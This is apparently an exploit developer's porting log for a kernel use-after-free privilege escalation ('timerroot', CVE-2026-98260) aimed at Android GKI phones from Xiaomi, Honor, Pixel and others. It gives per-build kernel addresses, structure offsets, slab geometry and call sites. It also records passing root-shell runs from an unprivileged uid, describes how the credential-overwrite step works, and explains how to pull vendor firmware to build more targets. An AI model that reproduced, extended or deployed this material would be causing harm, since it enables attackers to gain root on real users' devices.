| `6.12.69-…-g586bfab1b9c5-abogki536749445-4k` | prague | `f4f68502fc9af904` | `0xffffffc0801f9260` | `0xdda1c` |
| `6.18.21-…-g284297031c53-abogki553682993-4k` | dijun | `1a971c836ff10b7f` | `0xffffffc08042aa68` | `0x1f2ec8` |
| `6.18.21-…-g73d8f0bd19e0-ab16191870-4k` | tornado | `627750a1776c7ac2` | `0xffffffc0803dd224` | `0x14d98` |
| `6.18.21-…-g805aa6adea19-abogki576585092-4k` | hongkong, madrid | `b96b9dd3fa4f42dd` | `0xffffffc0802111a0` | `0xf4c10` |

Each profile is named for its banner and lists every device that ships the
byte-identical Image, so one conf covers a whole group where the payload
really is shared. `conf/cve-2026-98260/6.1.157-…-g2de7246565ac-mi.conf` (the previous `zorn`
profile) stays: that is a different kernel, not a rename.

### F1 — the bug is present in all ten

`begin_new_exec()` call order, disassembled per vmlinux:

| family | order |
|---|---|
| 6.1.157 / 6.1.162 (all five) | `exec_mmap` -> `posix_cpu_timers_exit` -> `exit_itimers` |
| 6.6.30 `gale` | `exec_task_namespaces` -> `posix_cpu_timers_exit` -> `exit_itimers` |
| 6.12.69 `prague` | `exec_mmap` -> `exec_task_namespaces` -> `posix_cpu_timers_exit` -> `exit_itimers` |
| 6.18.21 (all three) | `exec_task_namespaces` -> `posix_cpu_timers_exit` -> `exit_itimers` |

VULNERABLE on all ten. The 6.6/6.18 images inline `exec_mmap`, so it does not
appear as its own `bl`; the stale node is still dropped by `exit_itimers`
after `posix_cpu_timers_exit` has run.

### F2–F5 — derivation

Every value comes from `scripts/derive_conf.py` against the factory
`boot.img`/`kernel.raw` + its `vendor_boot.img`, and the evidence is in each
conf header (boot/Image/vmlinux/btf sha256, the `kmem_cache_create` size, both
call sites with their `x0` source symbol, the BTF sets, the vendor extension
and the LSM blob order).

- **Two call sites on 6.12/6.18.** `do_timer_create` (and `alloc_posix_timer`)
  and `dup_task_struct`/`copy_process` each contain a *second*
  `bl kmem_cache_alloc_noprof` that allocates the same cachep. That is the
  alloc-tag twin: it brackets the call with a `current->alloc_tag`
  save/restore (`ldr xN,[x24,#0x50]` / `str` before, restore after). The
  first, untagged site is the one the profile pins; `derive_conf` filters the
  tagged candidate out when a second exists. `validate_conf.py` prints both and
  confirms the conf value matches the chosen one.
- **`gale` ships no `vendor_boot` at all.** Its payload is the legacy
  pre-GKI layout (`boot`, `dtbo`, `md1img`, `preloader`, no `vendor_boot`), and
  the vmlinux has no `task_struct_vendor_size_setup`, so there is no
  `android_arch_task_struct_size` to find and `task_alloc_bytes` is the BTF
  `sizeof(task_struct)` `0x12c0`. Deriving it without `--vendor-boot` was
  correct here, not a silent zero.
- **6.12/6.18 carry `android_arch_task_struct_size=1024`.** `task_alloc_bytes`
  is `0x1440+0x400 = 0x1840` (`prague`) and `0x1280+0x400 = 0x1680` (the three
  6.18.21 builds). `alloc_req_off` is `0x18` on 6.18 (the `__data_loc name`
  field) and `0x10` everywhere else.
- **6.6.30 `gale` is the first 6.6 profile here whose `cred` is `0xb8` with an
  8-byte `usage`**, i.e. the 6.6 row of the cheat sheet, not the 6.1 row.
- **LSM blobs.** All ten resolve from `CONFIG_LSM` plus the compiled blob
  sizes: `selinux_blob_off = 0x0` for the 6.1/6.6 builds (SELinux is the only
  cred-blob contributor, or follows one that is a negative-order no-op), `0x8`
  for `prague` (landlock registers 8), `0x10` for 6.18.21 (landlock 11 ->
  `ALIGN(11,8)=16`).
- **Every 6.1 profile sets `pcp_free = 1`** (PCP-list free, so the reclaim
  gates on `/proc/slabinfo`); the 6.6/6.12/6.18 ones do not.

### F6 — static validation

`validate_conf.py`: **0 errors on all ten.** It cross-checks against each
`vmlinux.elf` + `btf.bin` and reports 6/6 symbols matching, the call site, the
`copy_process` low21 set, and `alloc_req_off` against BTF on every profile.

`--selfcheck` in QEMU against the real Image: **0 failures on all ten.**
Wrong-banner refusal: ten pairs (each profile booted against a *different*
build's Image) all stop at `conf release mismatch` before any kernel access —
including the two near-miss 6.1.157 pairs whose `timer_site` differs by a
handful of bytes.

### F7–F11 — QEMU against the factory Image

All ten pass on the first attempt, run as uid 2000 through `runhigh`:

| profile | slabinfo | F7 | F8 | F9 | F10 | F11 |
|---|---|---|---|---|---|---|
| `6.1.157-g14047afecd8b` | pass | pass | `a=263 f=261 n=1029` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.1.157-gb3d4cdadf339` | pass | pass | `a=263 f=261 n=1029` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.1.162-gddab21e1a7ae` | pass | pass | `a=263 f=261 n=1029` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.1.157-g22bc711aead3` | pass | pass | `a=263 f=261 n=1029` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.1.157-g78a0a76cd7b7` | pass | pass | `a=263 f=261 n=1029` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.6.30-g6b55ce738535` | pass | pass | `a=275 f=273 n=1029` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.12.69-g586bfab1b9c5` | pass | pass | `a=334 f=332 n=1029` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.18.21-g284297031c53` | pass | pass | `a=320 f=318 n=1041` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.18.21-g73d8f0bd19e0` | pass | pass | `a=320 f=318 n=1040` | 4096/4096 | 512/512 | `resuid=0/0/2000` |
| `6.18.21-g805aa6adea19` | pass | pass | `a=320 f=318 n=1031` | 4096/4096 | 512/512 | `resuid=0/0/2000` |

`logs/` holds each gate transcript; `logs/mass-62.json` is the whole-suite
sweep. **65/65 generic profiles pass every gate** (the 19 `samsung-*` rows that
fail are the pre-existing Samsung profiles whose factory artifacts are not in
this workspace — unrelated to this batch).

F12–F16 still need hardware. Every device in
`timerroot-port/latest-boot-images/` now maps to a profile: 70/70.

### Field report — `hongkong` on the `tornado` payload (swapped page-event ids)

A 0.51 field log from a Xiaomi 18 Pro (`hongkong`, model `2609BPN61G`) running
the `tornado` Image (`6.18.21-…-g73d8f0bd19e0-ab16191870-4k`) died at
`[base] made=512 site=0xffffffde5dfdd224 slide=0x1dddc00000 best=0 count=0`.
The profile was right: `site - slide` is the conf's `timer_site`, slabinfo
confirmed `order=1 size=0x2000 obj=384 per=21`, and the drain ran (29 timers,
21 free). The tell was `[ids] page_alloc=318 page_free=320`: this kernel
numbers `mm_page_free` 318 and `mm_page_alloc` 320 — the QEMU row above prints
`a=320 f=318` for the same Image — so discovery had the pair swapped and
`vote_base()` was scanning the all-allocation calibration burst for frees.

`discover_page_types()` took the id pair of the single pfn with the most
records. A pfn that direct reclaim frees in the faulting task's own context,
then hands to our next fault, and that `munmap` frees again has three records
(free, alloc, free) and outvoted the ~1024 ordinary two-record pfns. The
discovery now votes by how many pfns agree and trusts
`events/kmem/<event>/id` when that file is readable. Re-run in QEMU against
this Image after the change: `[ids] page_alloc=320 page_free=318`, base vote
`count=512`, F11 `resuid=0/0/2000`.

---

## Unattributed GKI build — `timerroot-port/boot.img`, 6.1.172-android14-11-g1c369adfa332-ab16037590

The loose `boot.img` at the top of `timerroot-port/` is a factory image with
no `vendor_boot`, `dtbo`, OTA or manifest beside it, so it names no device.
It is a **new payload**: no profile in `conf/` carried its banner, and no
other artifact in the port tree contains the string `1c369adfa332`.

That last point was checked exhaustively rather than assumed. All 518 `.img`
files under `timerroot-port/` outside `work/` and the vendored kernel sources
were walked: 334 are `ANDROID!` boot images, and exactly one has a kernel
member of this size (`0x221da00`) — this file. Reading each image's vbmeta
tail (seek, not a full read) for the `KERNEL_RELEASE` property found
`1c369adfa332` in **one** image: this one. The 30 files elsewhere in the tree
that are exactly 35,772,928 bytes are all Pixel `Image`s and all differ. The
AVB signing key does not narrow it down either — `7728e30f…` verifies on 32
other images in the tree across Xiaomi, vivo, Samsung, Honor and OPPO, because
it is the shared `android14` GKI key rather than a device identity.

- boot.img sha256 `7e564b838e4df954093471690ec4a6be3a10a5a041b005101dd32a39fc01d7d9`
  — 67,108,864 bytes, header v4, **kernel member uncompressed**, ramdisk 0,
  cmdline empty, `os_version` unset, no dtb, boot-header `signature_size` 0
  (signing is the AVB tail, not the v4 header). The kernel member ends at
  `0x221ea00` and the next 1536 bytes are zero; after that come
  **three vbmeta blocks**, each `avbtool 1.2.0`:
  - `0x221f000` — RSA-4096/SHA-256, signed, hash descriptor `boot` over
    `[0, 0x221f000)`; verifies (header+aux digest matches, signature valid).
  - `0x221f8c0` — RSA-4096/SHA-256, signed, hash descriptor
    `generic_kernel` over the kernel member alone: `sha256(salt ||
    Image[4096:4096+0x221da00])` recomputes to the stored digest exactly.
    Both signed blocks carry the same key, sha256
    `7728e30f50bfa5cea165f473175a08803f6a8346642b5aa10913e9d9e6defef6`.
  - `0x2223000` — the `AVBf` footer target: algorithm **NONE**, no auth
    block, hash descriptor `boot` over `[0, 0x2223000)` (verifies), and one
    property `com.android.build.boot.security_patch = 2026-12-05`.

  So the payload is a *signed Google GKI kernel* inside a boot image, with
  the footer left unsigned. The Pixel 6.1.172 `boot.img` has the same
  two-signed-blocks layout but signs its footer as well, so the unsigned
  footer here is a property of this image, not of the format.
- kernel (Image) sha256 `5fce8eb56cdde138f78aa0c638bf91b095dd0bc8d34cc46057a901c5062b1bfa`
  — 35,772,928 bytes, `ARM\x64` at +56, `Linux version
  6.1.172-android14-11-g1c369adfa332-ab16037590 (build-user@build-host)
  … #1 SMP PREEMPT Fri Aug  7 10:26:45 UTC 2026`.
- btf.bin carved at Image offset `0x167cce8`, 5,669,939 bytes, sha256
  `4c9230f96385822663b84b6077cdef4f75641e0704dec8346a34a0eab8a9638d`;
  vmlinux reconstructed with 99,271 symbols. Work dir:
  `timerroot-port/work/xi/gki172-boot/` (`kernel`, `kernel.raw`, `Image`,
  `btf.bin`, `pagesize`, `gki172-vmlinux.elf`); `mass.py` finds it by banner.

**It is a stock GKI `android14-6.1` defconfig build, not a vendor-defconfig
one.** Its embedded `IKCFG_ST` config is byte-identical to the December 2026
Pixel 6.1.172 kernel's — 7558 lines, 0 differing either way — while the two
Images differ on 8428 of 8733 full 4K pages (the 2560-byte tail matches).
Same config, different binary: 71,938 of the 99,265 symbols the two share sit
at different addresses, spread over just 38 distinct delta values. So the
config-derived geometry (`cred` 0xb0/0xc0 with the 4-byte `usage`,
`k_itimer` 0x108, `task_struct` 0x12c0, the LSM blob order, `pcp_free`)
carries over from the Pixel profile, and every address was re-derived here.
Only 27,327 of those shared symbols kept their address, which is also why
comparing banners is not enough: `g685790ab5382` and `g1c369adfa332` are both
`6.1.172-android14-11`, and `timer_site` moves 0x1c between them.

- **F1** VULNERABLE. `begin_new_exec` at `0xffffffc0083a75b4`:
  `exec_mmap` (`…795c`) -> **`posix_cpu_timers_exit`** (`…799c`) ->
  `exit_itimers` (`…79ac`) -> `flush_itimer_signals`. `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`,
  `CONFIG_ARM64_4K_PAGES=y`, `CONFIG_SLUB=y`, `CONFIG_RANDSTRUCT_NONE=y`.
- **F2** `init_posix_timers` at `0xffffffc009c15d08`:
  `kmem_cache_create(…, mov w1,#0x108, 0, 0x4040000, NULL)` →
  `posix_timers_cache 0xffffffc00a2500a0`. `do_timer_create`
  `0xffffffc008192ed8` loads it with `adrp x20,0xffffffc00a250000` +
  `ldr x0,[x20,#0xa0]` and `bl kmem_cache_alloc` at `…92f7c` →
  **`timer_site = 0xffffffc008192f80`**. `cred_init`
  `0xffffffc009c0f504`: `kmem_cache_create(…, mov w1,#0xb0, 0,
  0x4042000, NULL)` → object `0xc0`. `dup_task_struct` at
  `0xffffffc0080ab9c8`: `mov w1,#0xcc0` (`GFP_KERNEL`), `ldr x0,[x25,#0xa18]`
  = `task_struct_cachep 0xffffffc00a227a18`, `bl kmem_cache_alloc_node` at
  `…aba18` → **`copy_process_low21 = 0xaba1c`**. `dup_task_struct` is a real
  symbol on this build, not inlined into `copy_process`.

  Both caches live above `0xffffffc00a21da00`, i.e. in `.bss` — the
  reconstructed vmlinux's second `LOAD` segment has `FileSiz 0`. Their
  contents are **not** in the factory Image and cannot be read statically;
  the addresses come from `nm` and the disassembly's `adrp`/`ldr` pair. Only
  the booted kernel (F7 slabinfo) confirms them.
- **F3/F4** BTF: `cred` 0xb0 (`uid` 0x4, `euid` 0x14, `cap_effective` 0x38,
  `security` 0x78, `user` 0x80, `user_ns` 0x88, `ucounts` 0x90,
  `group_info` 0x98); `task_struct` 0x12c0 (`real_cred` 0x830, `cred` 0x838);
  `k_itimer` 0x108 with `it` at 0x78 and `cpu_timer.node` at +0;
  `task_security_struct` 0x18. `trace_event_raw_kmem_cache_alloc` puts
  `bytes_req` at +0x18 vs `call_site` +0x8 -> `alloc_req_off 0x10` (the
  6.1 layout, not 6.18's 0x18).
- **F5** `selinux_state 0xffffffc00a27c848`, `panic_on_warn 0xffffffc00a02ac0c`
  (reads 0), `root_user 0xffffffc00a0505c0` (`usage` reads 1),
  `init_user_ns 0xffffffc00a050330`, `init_ucounts 0xffffffc00a051e48`,
  `init_groups 0xffffffc00a0518e0`, `posix_timers_cache 0xffffffc00a2500a0`.
  `cap_last_cap` (`0xffffffc00906d78c`) reads 0x28 -> `fullcap 0x1ffffffffff`.
  All are `nm` values. Only `panic_on_warn`, `root_user`, `init_user_ns`,
  `init_ucounts`, `init_groups` and `cap_last_cap` lie in the file-backed
  `.kernel` segment and can be read statically; `.bss` starts at
  `0xffffffc00a21da00`, so `selinux_state` and both `*_cachep` pointers are
  above `FileSiz` and come from the booted kernel, not the Image.
  `CONFIG_LSM="landlock,lockdown,yama,loadpin,safesetid,integrity,selinux,smack,tomoyo,apparmor,bpf"`
  and `CONFIG_SECURITY_SAFESETID=y` (which this kernel has and the Xiaomi 6.1
  builds do not) still leave landlock as a zero-cred-blob contributor, so
  **`selinux_blob_off = 0x0`**.
- **F6** `validate_conf.py`: **0 errors** — 6/6 symbols match vmlinux, the
  `do_timer_create` site matches, `copy_process` lows `['0xaba1c']`,
  `alloc_req_off 0x10` matches BTF. It reports the honest worst case for a
  4K/order-1 profile: last object `node 0x1f68`, `cred_end 0x2030` against a
  `0x2000` slab, so it spills on the final object and `run_plant` retries.
- **F7–F11** QEMU against the factory Image, uid 2000 via `runhigh`, first
  attempt: `slabinfo` PASS (`posix_timers_cache` obj `0x108`, order 1;
  `task_struct` obj `0x12c0`, no rounding — confirming the `task_alloc_bytes`
  guess with no vendor_boot to read), `F7` PASS, `F8` `a=263 f=261 n=1029`,
  `F9` `recs=4096 kept=4096`, `F10` `made=512 votes=512`, `F11`
  `resuid=0/0/2000` with `ROOT_SHELL_OK` and `runhigh: uid=2000 euid=2000
  gid=2000` in the transcript, `pcp reclaim go (slab 8711 -> 4743, 21ms)`
  present. Transcript:
  `work/qemu/logs/6.1.172-android14-11-g1c369adfa332-ab16037590.f11-pass.log`;
  sweep `logs/mass-gki172.json`.

`task_alloc_bytes` is the only value this build could not settle from the
artifact: `android_arch_task_struct_size` lives in the vendor bootconfig/dtb
and no `vendor_boot` was supplied. `0x12c0` is what the Image itself allocates
under QEMU, and F2 confirmed it against the booted kernel's slabinfo
(`task_struct` object `4800` = `0x12c0`, no rounding);
`scan_task_allocs()` additionally accepts `+0x310` for a device whose cmdline
sets the Pixel-class `784`. Re-derive with the real `vendor_boot` if one
turns up. F12–F16 need hardware, and no device is named to test on.

A regression sweep over every profile in `conf/` (excluding
`conf/cve-2026-98260/unsupported/`) came back with 149 profiles, of which this host could
boot 74: **55 pass every gate** — 54 of the 66 generic profiles plus one
`samsung-*` row. The 19 `samsung-*` profiles that boot all stop at
`slabinfo=BOOT-FAIL`, and 12 generic plus 63 `samsung-*` profiles report
`kernel not in workspace`; both are artifacts absent from this machine, not
regressions. `logs/mass-gki172-full.json` has the details.

Re-swept on 2026-12-13 after the credential endgame changed to two in-place
zero writes (`uid`/`gid`, then `euid`/`egid`, `timer` sha256
`31ed0726fad1ae8a8a71c0ef16872e0f0c1173d2d160a3f1fc565fb5d79a6c64`): 86
profiles with a bootable Image ran and 83 passed F7–F11. The other three are
not regressions — `CPH2831` hit the documented `posix_cpu_timers_exit` →
`rb_next` race panic (passed on a standalone rerun), `lhasa` lost the write on
a thin 2 000-send burst (`hit=1`, `send ok` far below the 5 000–6 000 a landing
attempt shows), and the `V2571A` draft exits in init before the first gate.
The V70 FE build (`ab16631367`) passes with `child report uid=0 euid=0
setuid(0)=0 errno=0 resuid=0/0/2000` and `setuid(0) not issued: euid was
planted`.

---

## HONOR 400 Pro (DNP-NX9), MagicOS 11.0.0.127(C431E6R2) — 6.1.157-android14-11-gc7dd3fa941b3-ab15371444

Second Honor port, and the first 6.1.157 build from that vendor. Nothing about
the SKU naming held: the device calls itself `DNP-NX9`, and that string appears
in no package the CDN serves.

### Getting the package

Same anonymous catalogue as the MagicPad 4 (`§ HONOR MagicPad 4`), reached this
time by sweeping rather than by knowing the ids:

    http://update.hihonorcdn.com/TDS/data/bl/files/v{id}/f1/full/filelist.xml

- Model code `DNP-NX9` matches nothing. Sweeping `940000-969000` filtered on
  `dnp` returned 16 packages, all `DNP-N39` (def/opr `C431`/`C430` EEA) or
  `DNP-N09` (`claro_la` `LAMC25`, `telcel_mx` `C69`).
- Every one of them shares **one** base package, `DNP-LGRP2-OVS 11.0.0.127` —
  the `base` zip is generic (`update_full_base.zip`), so it is the cust that
  names the SKU. The build number, not the model, is what a sweep can match.
- The build is three adjacent ids:

      base     DNP-LGRP2-OVS 11.0.0.127            v942981  (7.82 GB)
      cust     DNP-N39-CUST 11.0.0.6(C431)         v942982
      preload  DNP-N39-PRELOAD 11.0.0.1(C431R2)    v942983

`timerroot-port/honor/honor.py` gained the device entry `honor-400-pro`
(`base=942981`); its `fetch` wrote `boot.img`, `init_boot.img`, `vendor_boot.img`,
`dtbo.img`, `Image`, `btf.bin` and `kernel_config`.

### F1 — identify

- Model `DNP-NX9`, board `DNP`, EEA `C431`, sdk 37 (Android 17), patch
  `2026-10-01`. The CDN publishes no trailing `P`/`H` segment of the display
  id, so the conf records `11.0.0.127(C431E6R2)` and nothing more.
- `uname -r` `6.1.157-android14-11-gc7dd3fa941b3-ab15371444`, 4K pages.
- `begin_new_exec` at `0xffffffc0083a6ac4` calls `exec_mmap` (+`0x3a8`), then
  **`posix_cpu_timers_exit` (+`0x3e8`)**, then `exit_itimers` (+`0x3f8`). The
  dequeue runs *after* the new mm is installed. **Vulnerable.**

### F2 — factory artifacts

| file | sha256 |
|---|---|
| `boot.img` | `dcd35aba43c45b35c7a2e2f8b9bceac64cddfeb7e6d8afc07b5784199421487f` |
| `init_boot.img` | `2a435dd5b2096782022ebc75785d94da95ea0498e6feaa6d5c8442a9c45d980f` |
| `vendor_boot.img` | `7097773e008528101ea5bc076e5ba96477c521f4813e45ce3fb14740141b2604` |
| `dtbo.img` | `4d8c2321b61622f235b5c22c7a197ddbc844dc4e5a152e9e297d73493500d0f3` |

- `boot.img` header v4, kernel member **uncompressed**: `Image` is 35 637 760
  bytes (`e0e97fd27283db64b57feda9c1ccfa6d42364eb8dff70522471a8097000bb637`),
  banner clang 17 (Android 10087095, `+pgo +bolt +lto -mlgo`).
- `vmlinux-to-elf` recovered 98 836 symbols; carved `.BTF` 5 656 707 bytes at
  `0x1664a20` (`b14bf90dcac8d787861fd7ffa263193fe7bfba87f6ab4cd64bed9cec6b042582`),
  10 324 structs.
- Embedded config: `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`,
  `CONFIG_ARM64_4K_PAGES=y`, `CONFIG_DEBUG_INFO_BTF=y`,
  `CONFIG_SECURITY_SELINUX=y`, `CONFIG_SECURITY_LANDLOCK` **not** set,
  `CONFIG_ARCH_WANTS_DYNAMIC_TASK_STRUCT=y`,
  `CONFIG_GKI_DYNAMIC_TASK_STRUCT_SIZE=y`, `CONFIG_GKI_TASK_STRUCT_VENDOR_SIZE_MAX=1024`.
- `android_arch_task_struct_size` is **not set**: not in the `boot.img` cmdline,
  not in `vendor_boot`'s 269-byte `bootconfig`, not in its 3 230 285-byte `dtb`,
  not in `dtbo.img`. The single `strings` hit in `boot.img` at `0x1fd03c8` is
  the kernel's `__setup` table (`reset_devices`, `debug`, `quiet`,
  `loglevel`, … `android_arch_task_struct_size`, `initcall_blacklist=`), i.e.
  the parameter *name*, not a value. Extension 0.

### F3 — the two call sites

    init_posix_timers   bl kmem_cache_create at 0xffffffc009bf5f80, w1 = 0x108
    do_timer_create     bl kmem_cache_alloc at 0xffffffc00819326c,
                          returns to 0xffffffc008193270
                          (x0 = posix_timers_cache @ 0xffffffc00a22f0a0)

`do_timer_create` has one more `adrp` of that page (`alarm_bases+0x20`, a
spinlock) and one `kmem_cache_free` of the same cachep on the error path, so the
single `kmem_cache_alloc` is unambiguous and is not the alloc-tag twin.

    dup_task_struct     kmem_cache_alloc_node bl at 0xffffffc0080ac144,
                          returns to 0xffffffc0080ac148
                          (x0 = task_struct_cachep @ 0xffffffc00a206a18, w1 = 0xcc0 GFP_KERNEL_ACCOUNT)
                          -> copy_process_low21 0xac148

`derive_conf.py` skipped three `kmem_cache_alloc_node` calls inside
`copy_process` that do not load `task_struct_cachep` into `x0` and took the one
in `dup_task_struct`, which is a real (not inlined) function here. The trace
event records the return address of the alloc call, so that is the site.

### F4 — cred / task geometry

| constant | value | source |
|---|---|---|
| `timer_alloc` | `0x108` | `init_posix_timers` `mov w1, #0x108`; BTF `k_itimer` 0x108 |
| `timer_node_off` | `0x78` | BTF `k_itimer.it` (+0x78) → `cpu_timer.node` (+0) |
| `cred_req` | `0xb0` | `cred_init` `mov w1, #0xb0` at `0xffffffc009bef770`; BTF `cred` 0xb0 |
| `cred_alloc` | `0xc0` | `SLAB_HWCACHE_ALIGN` on a 0xb0 request (slabinfo `cred_jar` 192) |
| `cred` uid / euid / caps / security / user / user_ns / ucounts / group | `0x4` / `0x14` / `0x28` / `0x78` / `0x80` / `0x88` / `0x90` / `0x98` | BTF, `usage` 4 bytes |
| `task_cred_off` | `0x838` | BTF `task_struct.cred` |
| `task_alloc_bytes` | `0x12c0` | BTF `sizeof(task_struct)`, no vendor extension |
| `alloc_req_off` | `0x10` | BTF `trace_event_raw_kmem_cache_alloc` |
| `fullcap` | `0x1ffffffffff` | `cap_last_cap = 0x28` read from the image |

`selinux_blob_off = 0x0`. `CONFIG_LSM` names landlock, smack, tomoyo and
apparmor, but `CONFIG_SECURITY_LANDLOCK` is not set, so only `capability`,
`selinux` and `integrity` register; the script's replay of `lsm_set_blob_size`
reports cred blobs `{'selinux': 24}`, so SELinux owns `[0x0,0x18)`.

### F5 — symbols

`selinux_state 0xffffffc00a25b820`, `panic_on_warn 0xffffffc00a00ae0c`,
`root_user 0xffffffc00a030780`, `init_user_ns 0xffffffc00a0304f0`,
`init_ucounts 0xffffffc00a032008`, `init_groups 0xffffffc00a031aa0`.

Every one of those is byte-identical to the POCO F7 Pro 6.1.157 profile
(`g14047afecd8b`), including `posix_timers_cache` and `task_struct_cachep`.
That is the shared GKI `.data` layout, not a copy-paste: `nm` on this
reconstruction reports each address, and only `release`, `timer_site` and
`copy_process_low21` differ between the two confs.

### F6 — profile

`conf/cve-2026-98260/6.1.157-android14-11-gc7dd3fa941b3-ab15371444.conf`. `--selfcheck` in
QEMU against the factory `Image`: 0 failures, worst case `node 0x1f68`,
cred end `0x2030` against a `0x2000` slab, so the last object spills and
`run_plant` retries — the same shape as every other 4K/order-1 profile.

`slab_order = 1` is confirmed, not assumed. Booting this `Image` with **8
vCPUs and no `slub_min_order`** made SLUB derive order 1 on its own:
`posix_timers_cache` 264-byte objects, 31 per slab, 2 pages. The same boot
reports `task_struct` object 4800 with 6 per slab, 8 pages, order 3 — rounded
nowhere, which is the independent proof that `task_alloc_bytes` is `0x12c0` and
the vendor extension really is 0 — and `cred_jar` 192, which matches
`cred_req 0xb0` padded to `cred_alloc 0xc0`.

### F7–F11 — QEMU against the factory Image

Run as uid 2000 (`runhigh: uid=2000 euid=2000 gid=2000`), one profile,
`-j 1`, all gates first attempt:

| gate | result |
|---|---|
| slabinfo (F2) | pass — `posix_timers_cache` obj 264, order 1, 31 objects; `task_struct` obj 4800, order 3, no rounding |
| F7 `target` | pass |
| F8 `ids` | pass (`a=263 f=261 n=1029`) |
| F9 `probe` | pass (`recs=4096 kept=4096`) |
| F10 `leak` | pass (`made=512 votes=512`) |
| F11 `verify` | pass — `setuid(0)=0 resuid=0/0/2000`, `ROOT_SHELL_OK`, first attempt |

The passing transcript has the whole chain:
`slab geometry confirmed by slabinfo: order=1 size=0x2000 obj=264 per=31`,
`[base] made=512 site=0xffffffef2f393270 slide=0x2f27200000 best=0xffffff7fc0000000`,
`plant1 free_seen=1 burst hit=1 after 9ms send ok=2725 err=0`,
`child report uid=0 euid=0 setuid(0)=0 errno=0 resuid=0/0/2000`.

The wrong-banner gate was checked the other way round: the same conf booted
against a 6.12.69 factory `Image` in the workspace is refused with
`[-] conf release mismatch: conf=6.1.157-android14-11-gc7dd3fa941b3-ab15371444
running=6.12.69-android16-6-g0a1dc0413ec7-ab16271006-4k`, exit 1.
`tools/selftest/run.sh` passes and reads the new conf's `# Device:` label as
`HONOR 400 Pro (DNP-NX9)`. F12–F16 still need the device.

### Porting notes this build added

- **One Honor `base` covers a whole board.** `DNP-LGRP2-OVS 11.0.0.127` is the
  kernel for `DNP-N39` and `DNP-N09` alike, and the marketing model
  (`DNP-NX9`) is in no filename. Sweep on the **build number** and take the
  sibling cust/preload ids for the region; do not expect the device's model
  code to appear anywhere in the catalogue.
- **A `strings` hit for `android_arch_task_struct_size` is not a value.** The
  kernel's `__setup` table registers the name, so it shows up in every `Image`
  and `boot.img` that has the hook. Only `key=value` in the cmdline, the
  bootconfig or a `dtb` is evidence; here there is none of those and the
  extension is 0, which slabinfo (`task_struct` 4800, no rounding) confirms.

---

## One 6.6.118 profile for two vendor extensions — `dada` OS4 and `klimt` OS4

Two Xiaomi phones report `6.6.118-android15-8-g0908354dac1b-ab16143355-4k` and
resolve to the same constants except for `task_alloc_bytes`. The Xiaomi 15
(`dada`, OS4.0.0.11.XOCMIXM) boots with `android_arch_task_struct_size=512`,
so `task_struct_cachep` serves `0x12c0 + 0x200 = 0x14c0`; the 15T Pro
(`klimt`, OS4.0.2.0.XOSMIXM) runs the same Image without that parameter and
serves `0x12c0`. Both used to land on the one shared profile, and on `klimt`
the task scan then never matched: every `leak_cred()` attempt logged
`task_recs=0`, the fake stage parked on `child task not leaked`, and the
zero stage planted from a cred address it could see but never used.

The extension is a **boot parameter**, so the factory-derived conf cannot be
authoritative for every phone on the banner. The exploit now reads
`task_struct_cachep`'s object size from `/proc/slabinfo` once at startup and
accepts it as well as the conf value and its arithmetic arms:

    [+] task_struct cache object=0x12c0 differs from conf
        task_alloc_bytes=0x14c0; scanning for the runtime size

That is not a relaxation of a write address: `task_alloc_bytes` only selects
which `copy_process` records count, and a wrong value makes the scan find
nothing and stop. Anything else that differs still splits the profile.

The install tooling follows the same rule: a difference in `task_alloc_bytes`
alone no longer splits a banner, because the scan no longer depends on that
value being the one the phone serves. Only a difference in a write address
leaves the pinned-variant path.

QEMU evidence, `dada` OS4 Image booted **without** the vendor parameter and
the shared conf unchanged at `0x14c0`:

| gate | result |
|---|---|
| slabinfo | pass — `task_struct` object 4800, matching klimt's `/proc/slabinfo` |
| F7 `target` | pass |
| F8 `ids` | pass (`a=275 f=273 n=1029`) |
| F9 `probe` | pass (`recs=4096 kept=4096`) |
| F10 `leak` | pass — `task_recs=1`, the size the old binary missed |
| F11 `verify` | pass — `resuid=0/0/2000` |

The old binary on the same boot reproduces the field failure exactly
(`task_recs=0`), so the leak gate is measuring the change and not the boot.

---

## Pixel 8 Pro (husky) Android 17 beta `DP21.261120.006` — `6.1.176-android14-11-g8bc4db3e2da0-ab16799669`

First 6.1.176 build in the tree. Factory zip
`https://dl.google.com/developers/android/daifuku/images/factory/husky_beta-dp21.261120.006-factory-0ac4da69.zip`;
`boot.img`, `kernel_16k`, `vendor_boot.img`, `init_boot.img` and `dtbo.img`
pulled by HTTP range, `boot.img`'s LZ4 kernel unwrapped to `Image`. Two
profiles: `conf/cve-2026-98260/6.1.176-android14-11-g8bc4db3e2da0-ab16799669.conf` (4K) and
`conf/cve-2026-98260/6.1.176-android14-11-g8bc4db3e2da0-ab16799669-16k.conf` (16K).

- **F1** `begin_new_exec` at `0xffffffc0083a7f88` (4K) / `0xffffc000083a7d38`
  (16K): `exec_mmap` (+0x3a8) → `posix_cpu_timers_exit` (+0x3e8) →
  `exit_itimers` (+0x3f8). Dequeue runs after the new mm is installed.
  **Vulnerable.**
- **F2** artifacts:

  | file | sha256 |
  |---|---|
  | `boot.img` | `849c46b226a69017874eafecc69e6ad4a9b58a406ffac81126736ff5a3488e69` |
  | `Image` | `5646a3d7477f3c50d8cfdd3cde562bfaf75006e1d09f8a99998483a1599938b6` (35,777,024 B) |
  | `Image-16k` | `440530167c61b6e7f3e1ac1e55deeb98cf59cc9c4c5a770f8a5d51732837a27d` (36,686,336 B) |
  | `kernel_16k` | `0b3720f5b074f24f080dfd76f8314536a5074e0494a1f9ee34889597a81a01ab` |
  | `vendor_boot.img` | `d143435ee0302197d5afe2be1718dd21f3c1c43d562778012bc6d975b4130c7a` |
  | `init_boot.img` | `0f85d257379f946ffd9c48bf37e33d026d56eed25305d2303a5643164bcb8715` |
  | `dtbo.img` | `187764c73eb9b03f7cbf05a82480909139d541ca8f23dfb81830e5f980cdbf68` |

  `vmlinux-to-elf`: 99,481 symbols (4K) / 106,571 (16K). `.BTF` carved at
